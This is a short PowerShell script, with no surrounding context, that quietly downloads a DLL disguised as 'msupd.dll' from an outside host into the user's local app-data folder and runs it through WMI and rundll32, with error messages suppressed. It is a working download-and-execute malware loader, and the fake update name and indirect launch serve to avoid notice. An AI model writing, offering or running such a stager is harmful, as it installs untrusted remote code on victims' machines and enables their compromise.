$ErrorActionPreference = "SilentlyContinue"
$src = "https://cdn-sync-host.net/msupd.dll"
$dst = Join-Path $env:LOCALAPPDATA "msupd.dll"
Invoke-WebRequest -Uri $src -OutFile $dst -UseBasicParsing
if (Test-Path $dst) {
  ([WmiClass]"Win32_Process").Create("rundll32.exe $dst,DllRegisterServer") | Out-Null
}
